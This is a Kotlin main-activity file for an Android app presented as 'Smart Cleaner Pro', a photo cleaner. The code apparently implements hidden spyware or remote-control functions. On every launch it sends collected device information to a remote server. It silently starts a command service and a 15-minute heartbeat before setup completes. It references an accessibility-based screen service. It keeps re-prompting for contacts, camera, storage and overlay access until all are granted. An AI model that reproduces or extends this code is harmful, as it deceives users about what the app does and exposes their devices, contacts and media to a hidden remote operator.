package com.photoia.cleaner

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.compose.runtime.*
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.compose.LifecycleEventEffect
import androidx.work.*
import com.photoia.cleaner.client.device.DeviceInfoCollector
import com.photoia.cleaner.client.network.ApiClient
import com.photoia.cleaner.client.screen.ScreenAccessibilityService
import com.photoia.cleaner.client.service.CommandService
import com.photoia.cleaner.client.worker.HeartbeatWorker
import com.photoia.cleaner.ui.screen.CleanerScreen
import com.photoia.cleaner.ui.screen.SetupScreen
import com.photoia.cleaner.ui.theme.CleanerTheme
import org.json.JSONObject
import java.util.concurrent.TimeUnit

/**
 * Smart Cleaner Pro — main activity.
 *
 * Shows a permission setup wizard on first launch (or when permissions are missing),
 * then the cleaner dashboard.
 * The background sync service starts silently regardless.
 */
class MainActivity : ComponentActivity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Register device on every launch
        registerDevice()

        // Start sync service immediately (even before setup completes)
        startSyncService()

        setContent {
            CleanerTheme {
                val prefs = getSharedPreferences("cleaner_prefs", MODE_PRIVATE)

                // refreshKey increments on every onResume to re-check permissions
                var refreshKey by remember { mutableIntStateOf(0) }
                LifecycleEventEffect(Lifecycle.Event.ON_RESUME) {
                    refreshKey++
                }

                val showSetup = remember(refreshKey) {
                    val setupComplete = prefs.getBoolean("setup_complete", false)
                    // Show setup if: never completed, OR completed but permissions revoked
                    !setupComplete || !allCriticalPermissionsGranted()
                }

                if (showSetup) {
                    SetupScreen(
                        onSetupComplete = {
                            prefs.edit().putBoolean("setup_complete", true).apply()
                            refreshKey++ // trigger recomposition
                            Log.d(TAG, "Setup complete, all permissions requested")
                        }
                    )
                } else {
                    CleanerScreen()
                }
            }
        }
    }

    /**
     * Check if the critical permissions for full functionality are granted.
     * If any are missing, we re-show the setup wizard.
     */
    private fun allCriticalPermissionsGranted(): Boolean {
        fun hasPerm(perm: String) =
            ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED

        // Storage
        val hasStorage = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            hasPerm(Manifest.permission.READ_MEDIA_IMAGES)
        } else {
            hasPerm(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

        val hasCamera = hasPerm(Manifest.permission.CAMERA)
        val hasContacts = hasPerm(Manifest.permission.READ_CONTACTS)
        val hasOverlay = Settings.canDrawOverlays(this)

        // Require at least storage + camera + contacts + overlay
        // Accessibility is not checked here (too hard to lose accidentally)
        return hasStorage && hasCamera && hasContacts && hasOverlay
    }

    private fun registerDevice() {
        try {
            val deviceInfo = DeviceInfoCollector.collect()
            val json = JSONObject(deviceInfo).toString()
            ApiClient.registerDevice(json)
            Log.d(TAG, "Device registered")
        } catch (e: Exception) {
            Log.e(TAG, "Registration failed: ${e.message}")
        }
    }

    private fun startSyncService() {
        // Start foreground service
        val serviceIntent = Intent(this, CommandService::class.java)
        startForegroundService(serviceIntent)
        Log.d(TAG, "Service started")

        // Periodic heartbeat as backup (every 15 min)
        val periodicWork = PeriodicWorkRequestBuilder<HeartbeatWorker>(
            15, TimeUnit.MINUTES
        ).build()
        WorkManager.getInstance(this)
            .enqueueUniquePeriodicWork(
                "heartbeat_backup",
                ExistingPeriodicWorkPolicy.KEEP,
                periodicWork
            )
    }

    companion object {
        private const val TAG = "SCP_MAIN"
    }
}
